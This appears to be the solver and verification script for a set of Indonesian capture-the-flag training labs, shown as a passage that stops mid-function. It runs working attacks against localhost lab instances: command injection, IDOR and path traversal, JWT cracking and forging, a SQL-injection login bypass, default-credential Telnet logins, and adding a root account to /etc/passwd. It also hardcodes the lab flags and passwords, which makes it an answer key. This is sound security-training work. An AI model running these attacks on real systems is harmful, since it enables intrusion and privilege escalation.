#!/usr/bin/env python3
"""Verifikasi semua lab cyber-ctf.

Menyerang lab versi vulnerable (harus berhasil),
lalu menyerang versi patched (harus ditolak).

Jalankan lab dulu, lalu:
    python3 solution/solve_all.py

Tanpa argumen = cek semua. Atau: python3 solution/solve_all.py 1 3
"""
import base64
import hashlib
import hmac
import html
import json
import os
import pathlib
import re
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

VULN = {1: "http://127.0.0.1:8001", 2: "http://127.0.0.1:8002",
        3: "http://127.0.0.1:8003", 4: "http://127.0.0.1:8004",
        6: "http://127.0.0.1:8006"}
PATCHED = {1: "http://127.0.0.1:8011", 2: "http://127.0.0.1:8002",
           3: "http://127.0.0.1:8013", 4: "http://127.0.0.1:8014",
           6: "http://127.0.0.1:8016"}
LAB1_FLAG = "b067c374-81f7-4b1f-b05b-7d884260355d"
LAB2_FLAG = "56b9ede8-8632-4e3b-86e8-3f4ac0bffca6"
LAB3_LOG_DIR = (pathlib.Path(__file__).resolve().parent.parent
                / "labs/03-idor-traversal/vulnerable/logs")
LAB3_TRAVERSAL = "/admin/logs?file=" + urllib.parse.quote(
    os.path.relpath("/etc/passwd", LAB3_LOG_DIR), safe="")
LAB5_VULN = ("127.0.0.1", 8023)
LAB5_PATCHED = ("127.0.0.1", 8024)
LAB5_ADMIN_PASS = "L4b05-Hard3n3d-Str0ng!"
LAB5_FLAG_USER = "db246410-8d12-45b4-a401-5aec7ab3c102"
LAB5_FLAG_ROOT = "457e926a-e26d-48c7-b94d-d0eb3481f7cd"
LAB6_SSH_VULN = ("127.0.0.1", 8022)
LAB6_SSH_PATCHED = ("127.0.0.1", 8026)
LAB6_SSH_USER = "ctf"
LAB6_SSH_PASS = "Alpwn3d_Ctf_2026"
LAB6_ROOT_USER = "pwnroot"
LAB6_ROOT_PASS = "Pwn3d-Alpwned!"
LAB6_ROOT_HASH = "$5$c4tKl98TUx2IfX56$Ky9QbyVslv9fffqyDRQlc2lSxPxOgsNmBYGv6u2mOz1"
LAB6_FLAG_USER = "a2119830-e1fd-4b72-9e8a-e94892e54276"
LAB6_FLAG_ROOT = "27aec492-0b17-4269-97f9-a38051c449e2"

LAB7_VULN = ("127.0.0.1", 8027)
LAB7_PATCHED = ("127.0.0.1", 8028)
LAB7_USER = "kofi"
LAB7_PASS = "K0fi-Ag3nt-2026!"
LAB7_STATE_DIR = "/srv/jenkins/workspace/infra/terraform.tfstate.d/prod"
LAB7_STATE = LAB7_STATE_DIR + "/terraform.tfstate"
LAB7_BACKUP = LAB7_STATE_DIR + "/terraform.tfstate.backup"
LAB7_LIVE_PASSWORD = "Pr0d-DB-M4st3r-7c4e1a92"
LAB7_OLD_PASSWORD = "Pr0d-DB-0ld-3f9b6d10"

LAB8_VULN = "http://127.0.0.1:8008"
LAB8_PATCHED = "http://127.0.0.1:8018"
LAB8_FLAG = "808b6a21-6b30-453d-aeb7-e63b035a4a6b"

GREEN, RED, DIM, RESET = "\033[32m", "\033[31m", "\033[2m", "\033[0m"
results = []


def check(name, ok, detail=""):
    results.append((name, ok))
    mark = f"{GREEN}PASS{RESET}" if ok else f"{RED}FAIL{RESET}"
    print(f"  [{mark}] {name}" + (f" {DIM}{detail}{RESET}" if detail else ""))


def req(url, data=None, cookie=None, timeout=8):
    body = urllib.parse.urlencode(data).encode() if data else None
    r = urllib.request.Request(url, data=body)
    if cookie:
        r.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), resp.headers
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), e.headers
    except Exception as e:
        return 0, str(e), {}


def get_cookie(headers, *names):
    """Ambil cookie pertama yang cocok dari daftar nama (lab2='sid', lab3='session')."""
    raw = headers.get("Set-Cookie", "") or ""
    names = names or ("session", "sid")
    for part in raw.split(";"):
        k, _, v = part.strip().partition("=")
        if k in names and v:
            return f"{k}={v}"
    return None


def alive(url):
    code, _, _ = req(url, timeout=3)
    return code != 0


# ---------------------------------------------------------------- LAB 1
def lab1():
    print("\nLAB 1 — Command Injection")
    if not alive(VULN[1]):
        print(f"  {DIM}skip: {VULN[1]} tidak jalan{RESET}")
        return
    payload = "hello; cat flag.txt #"
    code, body, _ = req(VULN[1] + "/index.php", {"inputText": payload})
    check("vulnerable: exploit berhasil ambil flag", LAB1_FLAG in body,
          LAB1_FLAG if LAB1_FLAG in body else "no flag")

    code, body, _ = req(PATCHED[1] + "/index.php", {"inputText": payload})
    leaked = LAB1_FLAG in body or "uid=" in body
    check("patched: exploit ditolak", not leaked, f"HTTP {code}")
    check("patched: hash tetap dihitung", len(body) > 0 and code == 200)


# ---------------------------------------------------------------- LAB 2
def lab2():
    print("\nLAB 2 — Client-side Auth Bypass")
    import pathlib

    p = pathlib.Path(__file__).resolve().parent.parent / "labs/02-client-auth-bypass/vulnerable/index.html"
    if p.exists():
        src = p.read_text()
        check("vulnerable: kredensial ada di source", "CREDS" in src)
        check("vulnerable: flag ada di source", "FLAG_CODES" in src)
        codes = src.split("FLAG_CODES = '")[1].split("'")[0]
        flag = "".join(chr(int(n)) for n in codes.split(","))
        check("vulnerable: flag bisa di-decode offline", flag == LAB2_FLAG, flag)

    if not alive(PATCHED[2]):
        print(f"  {DIM}skip: {VULN[2]} tidak jalan{RESET}")
        return
    code, _, hdrs = req(PATCHED[2] + "/login", {"user": "admin", "pass": "7f3a9c2e1b5d8f4a"})
    ck = get_cookie(hdrs)
    check("patched: login benar -> 303", code == 303, f"HTTP {code}")
    code, body, _ = req(PATCHED[2] + "/dashboard", cookie=ck)
    check("patched: flag hanya setelah login", LAB2_FLAG in body)
    code, body, _ = req(PATCHED[2] + "/dashboard")
    check("patched: tanpa sesi -> 403", code == 403, f"HTTP {code}")
    code, _, _ = req(PATCHED[2] + "/login", {"user": "admin", "pass": "salah"})
    check("patched: password salah -> 401", code == 401, f"HTTP {code}")


# ---------------------------------------------------------------- LAB 3
def lab3():
    print("\nLAB 3 — IDOR -> Cred Leak -> Path Traversal")
    if not alive(VULN[3]):
        print(f"  {DIM}skip: {VULN[3]} tidak jalan{RESET}")
        return

    # --- vulnerable ---
    code, _, hdrs = req(VULN[3] + "/login", {"username": "guest", "password": "guest2026"})
    ck = get_cookie(hdrs)
    check("vulnerable: login guest", code == 303 and ck is not None, f"HTTP {code}")

    code, body, _ = req(VULN[3] + "/api/ticket/1", cookie=ck)
    check("vulnerable: IDOR baca tiket user lain", code == 200 and "owner_id" in body)

    # cari tiket yang berisi kredensial
    cred = None
    for i in range(0, 12):
        c, b, _ = req(f"{VULN[3]}/api/ticket/{i}", cookie=ck)
        if c == 200 and "admin / " in b:
            cred = b.split("admin / ")[1].split(".")[0].split()[0].strip()
            break
    check("vulnerable: kredensial admin bocor di tiket", cred is not None, cred or "-")

    if cred:
        code, _, hdrs = req(VULN[3] + "/login", {"username": "admin", "password": cred})
        admin_ck = get_cookie(hdrs)
        check("vulnerable: login sebagai admin", code == 303, f"HTTP {code}")
        code, body, _ = req(VULN[3] + "/admin/", cookie=admin_ck)
        check("vulnerable: panel admin terbuka", code == 200 and "log_viewer" in body)
        code, body, _ = req(VULN[3] + LAB3_TRAVERSAL, cookie=admin_ck)
        check("vulnerable: path traversal berhasil", code == 200 and "root:x:0:0" in body, f"HTTP {code}")

    # --- patched ---
    if not alive(PATCHED[3]):
        print(f"  {DIM}skip: {PATCHED[3]} tidak jalan{RESET}")
        return
    code, _, hdrs = req(PATCHED[3] + "/login", {"username": "guest", "password": "guest2026"})
    pck = get_cookie(hdrs)
    code, body, _ = req(PATCHED[3] + "/api/ticket/1", cookie=pck)
    check("patched: IDOR diblok", code == 403, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/api/ticket/3", cookie=pck)
    check("patched: tiket sendiri tetap boleh", code == 200, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/api/users", cookie=pck)
    check("patched: daftar user diblok untuk non-admin", code == 403, f"HTTP {code}")

    code, _, hdrs = req(PATCHED[3] + "/login", {"username": "admin", "password": "Cl3arD3sk_Adm1n_2026"})
    ack = get_cookie(hdrs)
    code, body, _ = req(PATCHED[3] + LAB3_TRAVERSAL, cookie=ack)
    check("patched: traversal diblok", code == 400, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/admin/logs?file=app.log", cookie=ack)
    check("patched: log normal tetap jalan", code == 200, f"HTTP {code}")


# ---------------------------------------------------------------- LAB 4
def _b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def _b64u_dec(txt):
    return base64.urlsafe_b64decode(txt + "=" * (-len(txt) % 4))


def _jwt_sign(secret, signing_input):
    digest = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest()
    return _b64u(digest)


def _jwt_payload(token):
    return json.loads(_b64u_dec(token.split(".")[1]))


def _forge_admin(secret, exp=None):
    header = _b64u(json.dumps({"alg": "HS256", "typ": "JWT"},
                              separators=(",", ":")).encode())
    payload = _b64u(json.dumps(
        {"username": "admin", "role": "admin", "exp": exp or int(time.time()) + 3600},
        separators=(",", ":"),
    ).encode())
    return f"{header}.{payload}.{_jwt_sign(secret, header + '.' + payload)}"


def _crack_jwt_secret(token, words):
    """Coba semua kandidat secret dari wordlist; return secret atau None."""
    header, payload, sig = token.split(".")
    for w in words:
        if hmac.compare_digest(_jwt_sign(w, header + "." + payload), sig):
            return w
    return None


def lab4():
    print("\nLAB 4 — Infiltrator (JWT -> Admin -> SSH -> Root)")
    wordlist = (pathlib.Path(__file__).resolve().parent.parent /
                "labs/04-infiltrator/wordlist.txt")
    words = [w.strip() for w in wordlist.read_text().splitlines() if w.strip()] \
        if wordlist.exists() else []

    # --- vulnerable ---
    if not alive(VULN[4]):
        print(f"  {DIM}skip: {VULN[4]} tidak jalan{RESET}")
    else:
        code, _, hdrs = req(VULN[4] + "/login",
                            {"username": "user", "password": "password123"})
        ck = get_cookie(hdrs, "token")
        check("vulnerable: login user -> cookie JWT", code == 303 and ck is not None,
              f"HTTP {code}")

        if ck:
            tok = ck.split("=", 1)[1]
            try:
                payload = _jwt_payload(tok)
                ok_payload = payload.get("username") == "user" and payload.get("role") == "user"
            except Exception:
                ok_payload = False
            check("vulnerable: payload JWT berisi role=user", ok_payload)

            code, body, _ = req(VULN[4] + "/admin", cookie=ck)
            check("vulnerable: user biasa ditolak di /admin", code == 403, f"HTTP {code}")

            secret = _crack_jwt_secret(tok, words)
            check("vulnerable: secret HS256 bocor dari wordlist", secret is not None,
                  secret or "-")

            if secret:
                forged = _forge_admin(secret)
                code, body, _ = req(VULN[4] + "/admin", cookie="token=" + forged)
                leak = "SSH Access Credentials" in body and "ctf" in body
                check("vulnerable: token admin palsu diterima", code == 200, f"HTTP {code}")
                check("vulnerable: panel admin bocorkan kredensial SSH", leak)

    # --- patched ---
    if not alive(PATCHED[4]):
        print(f"  {DIM}skip: {PATCHED[4]} tidak jalan{RESET}")
        return

    code, _, hdrs = req(PATCHED[4] + "/login",
                        {"username": "user", "password": "password123"})
    pck = get_cookie(hdrs, "token")
    check("patched: login user -> cookie JWT", code == 303 and pck is not None,
          f"HTTP {code}")

    code, body, _ = req(PATCHED[4] + "/admin", cookie=pck)
    check("patched: user biasa ditolak di /admin", code == 403, f"HTTP {code}")

    forged = _forge_admin("!!!secret!!!")
    code, _, _ = req(PATCHED[4] + "/admin", cookie="token=" + forged)
    check("patched: token palsu (secret lama) ditolak", code in (401, 403), f"HTTP {code}")

    if pck:
        ptok = pck.split("=", 1)[1]
        weak = _crack_jwt_secret(ptok, words)
        check("patched: secret tidak ada di wordlist", weak is None, weak or "aman")

        # alg=none: signature kosong
        try:
            hdr = _b64u(json.dumps({"alg": "none", "typ": "JWT"},
                                   separators=(",", ":")).encode())
            pl = _b64u_dec(ptok.split(".")[1])
            none_tok = hdr + "." + _b64u(pl) + "."
            code, _, _ = req(PATCHED[4] + "/admin", cookie="token=" + none_tok)
            check("patched: alg=none ditolak", code in (401, 403), f"HTTP {code}")
        except Exception as e:
            check("patched: alg=none ditolak", False, str(e))


# ---------------------------------------------------------------- LAB 5
class _Telnet:
    """Klien Telnet mini untuk verifikasi Lab 05 (tanpa dependensi)."""
    IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240

    def __init__(self, host, port, timeout=5):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.buf = b""
        self.state = "normal"
        self.closed = False

    def _feed(self, data):
        out = bytearray()
        for b in data:
            if self.state == "normal":
                if b == self.IAC:
                    self.state = "iac"
                else:
                    out.append(b)
            elif self.state == "iac":
                if b == self.IAC:
                    out.append(b)
                    self.state = "normal"
                elif b in (self.WILL, self.WONT, self.DO, self.DONT):
                    self.state = "opt"
                elif b == self.SB:
                    self.state = "sb"
                else:
                    self.state = "normal"
            elif self.state == "opt":
                self.state = "normal"
            elif self.state == "sb":
                if b == self.IAC:
                    self.state = "sb_iac"
            elif self.state == "sb_iac":
                if b == self.SE:
                    self.state = "normal"
                elif b != self.IAC:
                    self.state = "sb"
        self.buf += bytes(out)

    def _recv(self, wait=0.15):
        self.sock.settimeout(wait)
        try:
            data = self.sock.recv(4096)
        except (socket.timeout, TimeoutError):
            return False
        except OSError:
            self.closed = True
            return False
        if not data:
            self.closed = True
            return False
        self._feed(data)
        return True

    def read_until_any(self, markers, timeout=5):
        """Baca sampai salah satu marker muncul; kembalikan (teks, marker)."""
        raw = [(m.encode() if isinstance(m, str) else m, m) for m in markers]
        end = time.time() + timeout
        while time.time() < end and not self.closed:
            hits = [(self.buf.find(mb), m) for mb, m in raw if mb in self.buf]
            if hits:
                idx, marker = min(hits, key=lambda h: (h[0], len(h[1])))
                mb = marker.encode() if isinstance(marker, str) else marker
                cut = idx + len(mb)
                out, self.buf = self.buf[:cut], self.buf[cut:]
                return out.decode("utf-8", "replace"), marker
            self._recv(0.15)
        hits = [(self.buf.find(mb), m) for mb, m in raw if mb in self.buf]
        if hits:
            idx, marker = min(hits, key=lambda h: (h[0], len(h[1])))
            mb = marker.encode() if isinstance(marker, str) else marker
            cut = idx + len(mb)
            out, self.buf = self.buf[:cut], self.buf[cut:]
            return out.decode("utf-8", "replace"), marker
        out, self.buf = self.buf, b""
        return out.decode("utf-8", "replace"), None

    def read_until(self, marker, timeout=5):
        text, found = self.read_until_any([marker], timeout)
        return text, found == marker

    def send(self, text):
        self.sock.sendall(text.encode("utf-8", "replace"))

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def _telnet_probe(host, port):
    """Cek port Telnet hidup dan menampilkan prompt login."""
    try:
        c = _Telnet(host, port, timeout=3)
        banner, ok = c.read_until("login: ", timeout=4)
        c.close()
        return ok, banner
    except OSError:
        return False, ""


def _telnet_login(port, user, password):
    """Login Telnet. Return (client, teks, berhasil)."""
    try:
        c = _Telnet("127.0.0.1", port, timeout=4)
    except OSError as e:
        return None, str(e), False
    banner, m = c.read_until_any(["login: ", "Too many"], timeout=4)
    if m != "login: ":
        c.close()
        return None, banner, False
    c.send(user + "\r\n")
    _, m = c.read_until_any(["Password: "], timeout=3)
    if m != "Password: ":
        c.close()
        return None, banner, False
    c.send(password + "\r\n")
    text, m = c.read_until_any(["$ ", "# ", "Login incorrect",
                                "Too many failed login attempts"], timeout=4)
    if m in ("$ ", "# "):
        return c, banner + text, True
    c.close()
    return None, banner + text, False


def _telnet_run(c, cmd, prompt="$ ", timeout=4):
    c.send(cmd + "\r\n")
    text, _ = c.read_until(prompt, timeout=timeout)
    return text


def _telnet_su(c, password, cur_prompt="$ ", new_prompt="# ", target="root"):
    """Jalankan `su <target>` lalu kirim password. Return (berhasil, teks)."""
    c.send(f"su {target}\r\n")
    _, m = c.read_until_any(["Password: "], timeout=3)
    if m != "Password: ":
        return False, "prompt Password tidak muncul"
    c.send(password + "\r\n")
    text, m = c.read_until_any([new_prompt, "su: Authentication failure"], timeout=4)
    if m == new_prompt:
        return True, text
    if m == "su: Authentication failure":
        tail, _ = c.read_until(cur_prompt, timeout=2)
        return False, text + tail
    return False, text


def lab5():
    print("\nLAB 5 — Nmap Commands: Telnet Weak Creds -> su root")
    vhost, vport = LAB5_VULN
    phost, pport = LAB5_PATCHED

    # --- vulnerable ---
    up, _ = _telnet_probe(vhost, vport)
    if not up:
        print(f"  {DIM}skip: telnet://{vhost}:{vport} tidak jalan{RESET}")
    else:
        check("vulnerable: port 8023 terbuka & menampilkan prompt login", True,
              "telnet")

        c, _, logged = _telnet_login(vport, "user", "user")
        check("vulnerable: login user/user berhasil (kredensial default)", logged)

        if c:
            out = _telnet_run(c, "cat /home/user/flag-user.txt", "$ ")
            check("vulnerable: flag user terbaca di /home/user/flag-user.txt",
                  LAB5_FLAG_USER in out,
                  LAB5_FLAG_USER if LAB5_FLAG_USER in out else "no flag")

            out = _telnet_run(c, "cat /root/flag-root-lab05.txt 2>/dev/null", "$ ")
            check("vulnerable: user biasa tidak bisa baca flag root",
                  LAB5_FLAG_ROOT not in out)

            ok_su, _ = _telnet_su(c, "root", "$ ", "# ")
            check("vulnerable: su root menerima password default 'root'", ok_su)

            if ok_su:
                out = _telnet_run(c, "cat /root/flag-root-lab05.txt", "# ")
                check("vulnerable: flag root terbaca setelah su root",
                      LAB5_FLAG_ROOT in out,
                      LAB5_FLAG_ROOT if LAB5_FLAG_ROOT in out else "no flag")

                out = _telnet_run(c, 'find / -type f -name "flag*" 2>/dev/null', "# ")
                both = ("/home/user/flag-user.txt" in out
                        and "/root/flag-root-lab05.txt" in out)
                check("vulnerable: find menemukan kedua file flag", both)
            else:
                check("vulnerable: flag root terbaca setelah su root", False,
                      "su gagal")
                check("vulnerable: find menemukan kedua file flag", False,
                      "su gagal")
            c.close()
        else:
            for name in (
                "vulnerable: flag user terbaca di /home/user/flag-user.txt",
                "vulnerable: user biasa tidak bisa baca flag root",
                "vulnerable: su root menerima password default 'root'",
                "vulnerable: flag root terbaca setelah su root",
                "vulnerable: find menemukan kedua file flag",
            ):
                check(name, False, "login user gagal")

    # --- patched ---
    up, _ = _telnet_probe(phost, pport)
    if not up:
        print(f"  {DIM}skip: telnet://{phost}:{pport} tidak jalan{RESET}")
        return

    _, text, logged = _telnet_login(pport, "user", "user")
    check("patched: login user/user ditolak",
          not logged and "Login incorrect" in text)

    _, text, logged = _telnet_login(pport, "root", "root")
    check("patched: login root/root ditolak",
          not logged and "Login incorrect" in text)

    c, _, logged = _telnet_login(pport, "admin", LAB5_ADMIN_PASS)
    check("patched: kredensial kuat admin diterima", logged)

    if c:
        ok_su, text = _telnet_su(c, "root", "$ ", "# ")
        check("patched: su root dengan password 'root' ditolak",
              not ok_su and "Authentication failure" in text)

        out1 = _telnet_run(c, "cat /home/user/flag-user.txt", "$ ")
        out2 = _telnet_run(c, "cat /root/flag-root-lab05.txt", "$ ")
        combined = out1 + out2
        check("patched: admin tidak bisa baca flag user maupun root",
              LAB5_FLAG_USER not in combined and LAB5_FLAG_ROOT not in combined
              and "Permission denied" in combined)
        c.close()
    else:
        check("patched: su root dengan password 'root' ditolak", False,
              "login admin gagal")
        check("patched: admin tidak bisa baca flag user maupun root", False,
              "login admin gagal")


# ---------------------------------------------------------------- LAB 6
class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Ambil respons 303 + Set-Cookie apa adanya (jangan ikuti redirect)."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


_NOREDIR_OPENER = urllib.request.build_opener(_NoRedirect)


def _req_noredir(url, data=None, timeout=8):
    body = urllib.parse.urlencode(data).encode() if data else None
    r = urllib.request.Request(url, data=body)
    try:
        with _NOREDIR_OPENER.open(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), resp.headers
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), e.headers
    except Exception as e:
        return 0, str(e), {}


def _tcp_alive(host, port):
    try:
        with socket.create_connection((host, port), timeout=2):
            return True
    except OSError:
        return False


_UUID_RE = re.compile(
    r"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}"
)


def _flag_preview(text):
    m = _UUID_RE.search(text)
    return m.group(0) if m else "no flag"


class _Lab6SSH:
    """Klien SSH mini untuk verifikasi Lab 06 (Paramiko)."""

    def __init__(self, host, port, username, password, timeout=6):
        import paramiko
        self._paramiko = paramiko
        self.client = paramiko.SSHClient()
        self.client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        self.client.connect(
            host, port=port, username=username, password=password,
            timeout=timeout, banner_timeout=timeout, auth_timeout=timeout,
            look_for_keys=False, allow_agent=False,
        )
        self.chan = self.client.invoke_shell(width=200, height=50)

    def read_until(self, markers, timeout=6):
        if isinstance(markers, str):
            markers = [markers]
        buf = ""
        end = time.time() + timeout
        while time.time() < end:
            if self.chan.recv_ready():
                data = self.chan.recv(8192)
                if not data:
                    break
                buf += data.decode("utf-8", "replace")
                for marker in markers:
                    if marker in buf:
                        return buf, marker
            elif self.chan.closed:
                break
            else:
                time.sleep(0.05)
        return buf, None

    def run(self, command, prompt, timeout=6):
        self.chan.sendall((command + "\r").encode("utf-8"))
        text, marker = self.read_until(prompt, timeout=timeout)
        return text, marker == prompt

    def su(self, target, password, cur_prompt, root_prompt, timeout=6):
        self.chan.sendall(("su " + target + "\r").encode("utf-8"))
        text, marker = self.read_until(["Password: ", cur_prompt], timeout=4)
        if marker != "Password: ":
            return False, text
        self.chan.sendall((password + "\r").encode("utf-8"))
        text2, marker2 = self.read_until([root_prompt, cur_prompt], timeout=timeout)
        return marker2 == root_prompt, text + text2

    def close(self):
        try:
            self.client.close()
        except Exception:
            pass


def lab6():
    print("\nLAB 6 — Alpwned (SQLi -> Dashboard Leak -> SSH -> /etc/passwd Race -> Root)")
    host = "127.0.0.1"
    prompt_user = "ctf@alpine-prod:~$ "
    prompt_root = "pwnroot@alpine-prod:~# "
    leaked_pass = None

    # --- vulnerable web ---
    if not alive(VULN[6]):
        print(f"  {DIM}skip: {VULN[6]} tidak jalan{RESET}")
    else:
        code, _, hdrs = _req_noredir(VULN[6] + "/login",
                                     {"username": "guest", "password": "guest"})
        ck = get_cookie(hdrs)
        check("vulnerable: login guest biasa berhasil",
              code == 303 and ck is not None, f"HTTP {code}")

        code, _, hdrs = _req_noredir(VULN[6] + "/login",
                                     {"username": "admin' OR '1'='1", "password": "x"})
        ack = get_cookie(hdrs)
        check("vulnerable: SQLi login bypass diterima",
              code == 303 and ack is not None, f"HTTP {code}")

        if ack:
            code, body, _ = req(VULN[6] + "/dashboard", cookie=ack)
            check("vulnerable: SQLi membuka Admin Dashboard",
                  code == 200 and "Admin Dashboard" in body, f"HTTP {code}")
            leak = (code == 200 and "SSH Port" in body and LAB6_SSH_USER in body
                    and LAB6_SSH_PASS in body and "8022" in body)
            check("vulnerable: dashboard bocorkan kredensial SSH", leak)
            m = re.search(r"<tr><td>Password</td><td><code>([^<]+)</code>",
                          body)
            if m:
                leaked_pass = html.unescape(m.group(1)).strip()
        else:
            check("vulnerable: SQLi membuka Admin Dashboard", False, "tidak ada cookie")
            check("vulnerable: dashboard bocorkan kredensial SSH", False, "tidak ada cookie")

    # --- vulnerable SSH: ctf -> flag user -> passwd race -> root ---
    ssh_up = _tcp_alive(*LAB6_SSH_VULN)
    if not ssh_up:
        print(f"  {DIM}skip: ssh://{LAB6_SSH_VULN[0]}:{LAB6_SSH_VULN[1]} tidak jalan{RESET}")
    else:
        try:
            ssh = _Lab6SSH(host, LAB6_SSH_VULN[1], LAB6_SSH_USER,
                           leaked_pass or LAB6_SSH_PASS)
        except Exception as e:
            ssh = None
            check("vulnerable: login SSH ctf dengan password dari dashboard",
                  False, f"{type(e).__name__}: {e}")
        if ssh is not None:
            hello, marker = ssh.read_until(prompt_user, timeout=8)
            logged = (marker == prompt_user)
            check("vulnerable: login SSH ctf dengan password dari dashboard",
                  logged, "shell" if logged else hello[-80:].replace("\r", " "))

            if logged:
                out, ok = ssh.run("id", prompt_user)
                check("vulnerable: shell SSH sebagai uid 1000(ctf)",
                      ok and "uid=1000(ctf)" in out)

                out, ok = ssh.run("cat /home/flag-user.txt", prompt_user)
                check("vulnerable: flag user terbaca di /home/flag-user.txt",
                      ok and LAB6_FLAG_USER in out, _flag_preview(out))

                out, ok = ssh.run("cat /root/flag-root.txt", prompt_user)
                check("vulnerable: user biasa tidak bisa baca flag root",
                      ok and "Permission denied" in out and LAB6_FLAG_ROOT not in out)

                out, ok = ssh.run("ls -l /etc/passwd", prompt_user)
                check("vulnerable: /etc/passwd world-writable (mode 666)",
                      ok and "-rw-rw-rw-" in out and "/etc/passwd" in out)

                out, ok = ssh.run("ps aux", prompt_user)
                check("vulnerable: proses root passwd-reset.sh terlihat",
                      ok and "passwd-reset.sh" in out and "root" in out)

                root_ok = False
                for _ in range(8):
                    payload = (f"echo '{LAB6_ROOT_USER}:{LAB6_ROOT_HASH}:0:0:"
                               "root:/root:/bin/sh' >> /etc/passwd")
                    out, ok = ssh.run(payload, prompt_user)
                    if not ok:
                        continue
                    root_ok, _ = ssh.su(LAB6_ROOT_USER, LAB6_ROOT_PASS,
                                        prompt_user, prompt_root, timeout=6)
                    if root_ok:
                        break
                    time.sleep(0.2)
                check("vulnerable: akun UID 0 via /etc/passwd + race su berhasil",
                      root_ok)

                if root_ok:
                    out, ok = ssh.run("id", prompt_root)
                    check("vulnerable: shell root (uid=0) didapat",
                          ok and "uid=0(" in out)

                    out, ok = ssh.run("cat /root/flag-root.txt", prompt_root)
                    check("vulnerable: flag root terbaca setelah root",
                          ok and LAB6_FLAG_ROOT in out, _flag_preview(out))

                    out, ok = ssh.run(
                        "find / -type f -name 'flag*' 2>/dev/null", prompt_root)
                    both = ("/home/flag-user.txt" in out
                            and "/root/flag-root.txt" in out)
                    check("vulnerable: find menemukan kedua file flag", ok and both)
                else:
                    check("vulnerable: shell root (uid=0) didapat", False,
                          "race su gagal")
                    check("vulnerable: flag root terbaca setelah root", False,
                          "race su gagal")
                    check("vulnerable: find menemukan kedua file flag", False,
                          "race su gagal")
            else:
                for name in (
                    "vulnerable: shell SSH sebagai uid 1000(ctf)",
                    "vulnerable: flag user terbaca di /home/flag-user.txt",
                    "vulnerable: user biasa tidak bisa baca flag root",
                    "vulnerable: /etc/passwd world-writable (mode 666)",
                    "vulnerable: proses root passwd-reset.sh terlihat",
                    "vulnerable: akun UID 0 via /etc/passwd + race su berhasil",
                    "vulnerable: shell root (uid=0) didapat",
                    "vulnerable: flag root terbaca setelah root",
                    "vulnerable: find menemukan kedua file flag",
                ):
                    check(name, False, "login SSH gagal")
            ssh.close()
        else:
            # Login SSH gagal (kredensial/transport); catat cek turunan gagal.
            for name in (
                "vulnerable: shell SSH sebagai uid 1000(ctf)",
                "vulnerable: flag user terbaca di /home/flag-user.txt",
                "vulnerable: user biasa tidak bisa baca flag root",
                "vulnerable: /etc/passwd world-writable (mode 666)",
                "vulnerable: proses root passwd-reset.sh terlihat",
                "vulnerable: akun UID 0 via /etc/passwd + race su berhasil",
                "vulnerable: shell root (uid=0) didapat",
                "vulnerable: flag root terbaca setelah root",
                "vulnerable: find menemukan kedua file flag",
            ):
                check(name, False, "login SSH gagal")

    # --- patched web ---
    if not alive(PATCHED[6]):
        print(f"  {DIM}skip: {PATCHED[6]} tidak jalan{RESET}")
    else:
        code, _, hdrs = _req_noredir(PATCHED[6] + "/login",
                                     {"username": "guest", "password": "guest"})
        pck = get_cookie(hdrs)
        check("patched: login guest tetap berfungsi",
              code == 303 and pck is not None, f"HTTP {code}")

        code, body, _ = req(PATCHED[6] + "/dashboard", cookie=pck)
        no_leak = (LAB6_SSH_PASS not in body and "SSH Access" not in body
                   and "Password" not in body)
        check("patched: dashboard tidak membocorkan kredensial SSH",
              code == 200 and no_leak, f"HTTP {code}")

        code, _, _ = req(PATCHED[6] + "/admin", cookie=pck)
        check("patched: panel admin ditolak untuk guest", code == 403,
              f"HTTP {code}")

        code, _, hdrs = _req_noredir(PATCHED[6] + "/login",
                                     {"username": "admin' OR '1'='1", "password": "x"})
        check("patched: payload SQLi ditolak (parameterized query)",
              code == 401 and get_cookie(hdrs) is None, f"HTTP {code}")

    # --- patched SSH: password auth dimatikan ---
    if not _tcp_alive(*LAB6_SSH_PATCHED):
        print(f"  {DIM}skip: ssh://{LAB6_SSH_PATCHED[0]}:{LAB6_SSH_PATCHED[1]} tidak jalan{RESET}")
        return
    try:
        import paramiko
        pc = paramiko.SSHClient()
        pc.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        denied = False
        detail = ""
        try:
            pc.connect(
                host, port=LAB6_SSH_PATCHED[1], username=LAB6_SSH_USER,
                password=LAB6_SSH_PASS, timeout=4, banner_timeout=4,
                auth_timeout=4, look_for_keys=False, allow_agent=False,
            )
            detail = "login tidak terduga berhasil"
        except paramiko.AuthenticationException:
            denied = True
            detail = "password ditolak"
        finally:
            try:
                pc.close()
            except Exception:
                pass
        check("patched: kredensial SSH bocor ditolak (password auth nonaktif)",
              denied, detail)
    except ImportError as e:
        check("patched: kredensial SSH bocor ditolak (password auth nonaktif)",
              False, f"paramiko tidak tersedia: {e}")


# ---------------------------------------------------------------- LAB 7
def _lab7_exec(port, command):
    """Jalankan satu perintah lewat exec SSH di simulator Lab 07."""
    import paramiko
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect("127.0.0.1", port=port, username=LAB7_USER, password=LAB7_PASS,
                   timeout=6, banner_timeout=6, auth_timeout=6,
                   look_for_keys=False, allow_agent=False)
    try:
        _, stdout, _ = client.exec_command(command, timeout=8)
